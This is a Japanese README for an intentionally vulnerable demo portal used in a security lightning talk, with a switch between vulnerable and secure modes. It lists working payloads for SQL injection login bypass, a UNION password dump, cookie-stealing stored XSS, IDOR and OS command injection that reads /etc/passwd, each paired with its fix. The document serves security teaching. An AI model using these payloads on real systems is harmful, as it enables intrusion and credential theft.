# シス研ポータル（Webアプリ脆弱性デモ）

LT でWebアプリの脆弱性を実演するための、**わざと脆弱に作った**架空のサークル内ポータルです。
画面右上のスイッチで **🔓脆弱モード / 🔒安全モード** を切り替えられるので、
「攻撃が成功する → 対策すると防げる」を同じ画面で見せられます。

> [!WARNING]
> 学習・デモ専用です。**インターネットや学内LANに公開しないでください。**
> `compose.yaml` では `127.0.0.1` にのみバインドしています。
> 他人のサービスに同じ攻撃を試すと不正アクセス禁止法違反になります。

## 起動

```sh
docker compose up -d --build
# → http://localhost:8080
```

停止は `docker compose down`。デモをやり直すときはトップページの「初期化」ボタンを押してください（DB・盗まれたCookie・ログイン状態がリセットされます）。

テスト用アカウント: `alice / alice123`、`bob / bob456`

## 収録している脆弱性

| # | 脆弱性 | 場所 | 攻撃例 | 対策（安全モード） |
|---|--------|------|--------|--------------------|
| 1 | SQLインジェクション（認証回避） | ログイン | ユーザー名 `admin' --`、パスワードは任意 | プレースホルダ |
| 2 | SQLインジェクション（UNION） | 掲示板の検索 | `' UNION SELECT id, username, password, role FROM users --` | プレースホルダ |
| 3 | 格納型XSS → セッションハイジャック | 掲示板の投稿 | `<img src=x onerror="fetch('/evil/collect?c='+document.cookie)">` | `html/template` の自動エスケープ + CSP + HttpOnly Cookie |
| 4 | IDOR（アクセス制御の不備） | マイページ | `/users/3` → `/users/1` に書き換え | リソース単位の認可チェック |
| 5 | OSコマンドインジェクション | サーバー管理（ping） | `127.0.0.1; cat /etc/passwd` | 入力検証 + シェルを介さず `exec.Command` に引数を個別に渡す |

脆弱な実装と安全な実装は [app/main.go](app/main.go) の各ハンドラに `VULNERABLE:` / `SECURE:` コメント付きで並べてあるので、そのままスライドに貼れます。
SQLとコマンドは「実際に実行された文字列」を画面に表示するので、何が起きたのか観客にも伝わります。

## LT のデモ台本（5分版の例）

1. **つかみ（30秒）**「部室サーバーの管理、ちゃんとできてますか？」→ シス研ポータルを見せる
2. **SQLi（1分）** ログイン画面で `admin' --` → 部長としてログイン成功。実行されたSQLを見せて `--` 以降がコメントになったことを解説
3. **UNION（30秒）** 掲示板の検索にUNIONを入れる → 全員の**平文**パスワードが掲示板に並ぶ
4. **XSS（1分30秒）**
   - alice でログインし、XSSペイロードを投稿
   - 別ブラウザ（シークレットウィンドウ）で ob_kaicho（`ob-pass-1998`）としてログインし、掲示板を開くだけ
   - 「😈 攻撃者」ページに OB会長の Cookie が届いている → 「この Cookie で成りすます」で OB会長としてログイン
5. **IDOR（30秒）** マイページの URL を `/users/1` に変えて部長の秘密メモを見る
6. **コマンドインジェクション（30秒）** ping に `127.0.0.1; cat /etc/passwd` や `127.0.0.1; env`
7. **対策（30秒）** スイッチを安全モードにして同じ攻撃をやり直す → すべて失敗。コードの差分を見せる
   - 安全モードの XSS では、エスケープされた文字列がそのまま表示されます（CSP と HttpOnly も有効）

## 構成

```
.
├── compose.yaml
└── app/
    ├── Dockerfile        # マルチステージ: golang:1.26 でビルド → debian-slim + iputils-ping、非rootで実行
    ├── go.mod / go.sum   # 外部依存は modernc.org/sqlite（pure Go の SQLite）のみ
    ├── main.go           # net/http のみで実装（脆弱版と安全版を併記）
    └── templates/        # html/template（go:embed でバイナリに同梱）
```

- DB は SQLite。起動時と「初期化」ボタンで毎回作り直します。
- セッション・モード・盗まれた Cookie はメモリ上に保存しているので、コンテナを再起動するとリセットされます。

### Docker を使わずに動かす

```sh
cd app && go run .
# ADDR=127.0.0.1:8080 などで待ち受けアドレスを変えられます
```

## LT スライド

[slides/slides.md](slides/slides.md) に [Marp](https://marp.app/) 形式の Markdown で書いています。

- **VS Code でプレビュー**: 推奨拡張の「Marp for VS Code」を入れて `slides.md` を開き、プレビューを表示
- **ビルド（Docker で Marp CLI を実行するので Node.js は不要）**

```sh
cd slides
make html   # → dist/slides.html
make pdf    # → dist/slides.pdf
make pptx   # → dist/slides.pptx
make watch  # → http://localhost:8081 でライブプレビュー
```

`slides/dist/` は `.gitignore` 済みなので、Git では Markdown だけを管理します。
